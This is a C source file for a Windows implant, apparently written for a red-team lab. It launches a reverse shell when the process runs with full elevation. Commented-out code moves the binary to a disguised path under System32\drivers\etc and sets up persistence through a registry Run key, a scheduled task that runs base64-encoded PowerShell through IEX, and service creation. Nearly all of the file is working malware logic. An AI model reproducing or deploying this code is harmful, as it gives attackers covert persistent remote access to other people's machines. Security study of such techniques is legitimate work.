#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>

#include "reverse_shell.c"
#include "task_scheduler.c"
#include "service.c"

wchar_t destFileLocation[MAX_PATH];

TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;

void setProcessElevationType(){
    HANDLE hProcToken;

    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hProcToken);
    DWORD returnLenght = 0;
    GetTokenInformation(hProcToken, TokenElevationType, &elevationType, sizeof(elevationType), &returnLenght);
}

void moveFileToStealthLocation(char *currentPath){

    wchar_t wcCurrentPath[MAX_PATH];
    size_t convertedChars = 0;
    mbstowcs_s(&convertedChars, wcCurrentPath, MAX_PATH, currentPath, _TRUNCATE);
    _wrename(wcCurrentPath, destFileLocation);
}

void addValueToRegistry(HKEY hkValue, LPCSTR *subKeyName, LPCSTR *valueName, LPCSTR *data){
    HKEY hKey;

    RegOpenKeyExA(hkValue, subKeyName, 0, KEY_WRITE, &hKey); // TODO: mettre HKEY_LOCAL_MACHINE si admin
    RegSetValueExA(hKey, valueName, 0, REG_SZ, data, strlen(data)+1);
    
    RegCloseKey(hKey);
}

int main(int argc, char** argv)
{
    setProcessElevationType();
    if (elevationType == TokenElevationTypeFull) {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        const wchar_t* destLoc = L"\\System32\\drivers\\etc\\AAcontacts.exe";
        swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        // moveFileToStealthLocation(argv[0]);
        // addValueToRegistry(HKEY_LOCAL_MACHINE, "SOFTWARE\\Classes\\.mp3", "ReverseShell", destFileLocation);
        // system("schtasks.exe /Create /F /TN \"AAAAAAAA\" /TR \"cmd /c start /min \\\"\\\" powershell.exe -Command IEX([System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String((Get-ItemProperty -Path HKCU:\\SOFTWARE\\ATOMIC-T1053.005).test)))\" /sc daily /st");
        // createTask(destFileLocation);
        // modifyService(destFileLocation);
        // createService();
        startReverseShell();
    } else {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        const wchar_t* destLoc = L"\\Users\\lab\\Contacts\\contacts.exe";
        swprintf(destFileLocation, MAX_PATH, L"%ls%ls", windir, destLoc);

        // moveFileToStealthLocation(argv[0]);
        // addValueToRegistry(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "ReverseShell", destFileLocation);
        // startReverseShell();
    }

    return 0;
}